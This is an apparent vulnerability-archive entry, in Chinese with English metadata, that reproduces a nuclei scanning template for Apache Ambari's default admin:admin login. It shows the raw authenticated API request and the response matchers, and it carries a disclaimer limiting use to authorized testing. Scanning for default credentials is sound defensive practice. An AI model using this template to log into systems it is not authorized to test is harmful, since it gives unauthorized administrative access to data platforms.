---
title: 'ambari-default-login: Apache Ambari Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Ambari
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ambari/ambari-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ZRTe19UzE7YTvov20qXmad3s2KxFD5b4fyA_wcOzdh8Ed9-lpm_RMFRTaXiYJ1Mu1oUbirZp0lF6KE6XfzFP
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ambari-default-login.yaml
- https://community.cloudera.com/t5/Support-Questions/default-username-password-for-Ambari/td-p/129731
- https://docs.acceldata.io/odp/documentation/log-in-to-apache-ambari
- https://www.clemlab.com/docs/1.1.6.0/setup-odp/login-ambari-server/
- https://docs.oracle.com/en-us/iaas/Content/bigdata/hadoop-odh-open.htm
- https://customer.precisely.com/s/article/How-to-change-Ambari-Console-default-Password-360043053794
- https://docs.teradata.com/r/Hortonworks-Data-Platform-for-Teradata-Administrator-Guide/August-2020/Managing-HDP-in-the-Teradata-Environment/Changing-Default-Passwords
- https://piyushroutray.com/2018/03/20/forgot-ambari-password/
- https://stackoverflow.com/questions/47962654/unable-to-login-via-default-login-credentials-of-admin-in-ambari
- https://blog.e-zest.com/installing-and-setting-hdfs-cluster-through-ambari
- https://s4e.io/tools/apache-ambari-default-credentials-scanner
- https://ambari.apache.org/docs/next/quick-start/installation-guide/
- https://gist.github.com/dvasilen/9022a7f2847d21e18607
---

# ambari-default-login: Apache Ambari Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZRTe19UzE7YTvov20qXmad3s2KxFD5b4fyA_wcOzdh8Ed9-lpm_RMFRTaXiYJ1Mu1oUbirZp0lF6KE6XfzFP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Ambari
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Apache Ambari default admin login was discovered.

## PoC

```yaml
id: ambari-default-login

info:
  name: Apache Ambari Default Login
  author: pdteam
  severity: high
  description: An Apache Ambari default admin login was discovered.
  reference:
    - https://ambari.apache.org/1.2.0/installing-hadoop-using-ambari/content/ambari-chap3-1.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: ambari,default-login,apache,vuln

http:
  - raw:
      - |
        GET /api/v1/users/admin?fields=*,privileges/PrivilegeInfo/cluster_name,privileges/PrivilegeInfo/permission_name HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork
    matchers:
      - type: word
        words:
          - '"Users" : {'
          - 'AMBARI.'
        condition: and
# digest: 490a0046304402202da9b110aec77b5386323f1624d98ac30e593304a072904e1b6b49930ea463cc02204b6b09e52189e305458fdb437179a318ad170d32a3eb0fa3e89577d999e9eb16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ambari-default-login-apache-ambari-default-login.yaml`](../../pocs/2025/2025_ambari-default-login-apache-ambari-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ambari/ambari-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ambari-default-login.yaml
- https://community.cloudera.com/t5/Support-Questions/default-username-password-for-Ambari/td-p/129731
- https://docs.acceldata.io/odp/documentation/log-in-to-apache-ambari
- https://www.clemlab.com/docs/1.1.6.0/setup-odp/login-ambari-server/
- https://docs.oracle.com/en-us/iaas/Content/bigdata/hadoop-odh-open.htm
- https://customer.precisely.com/s/article/How-to-change-Ambari-Console-default-Password-360043053794
- https://docs.teradata.com/r/Hortonworks-Data-Platform-for-Teradata-Administrator-Guide/August-2020/Managing-HDP-in-the-Teradata-Environment/Changing-Default-Passwords
- https://piyushroutray.com/2018/03/20/forgot-ambari-password/
- https://stackoverflow.com/questions/47962654/unable-to-login-via-default-login-credentials-of-admin-in-ambari
- https://blog.e-zest.com/installing-and-setting-hdfs-cluster-through-ambari
- https://s4e.io/tools/apache-ambari-default-credentials-scanner
- https://ambari.apache.org/docs/next/quick-start/installation-guide/
- https://gist.github.com/dvasilen/9022a7f2847d21e18607
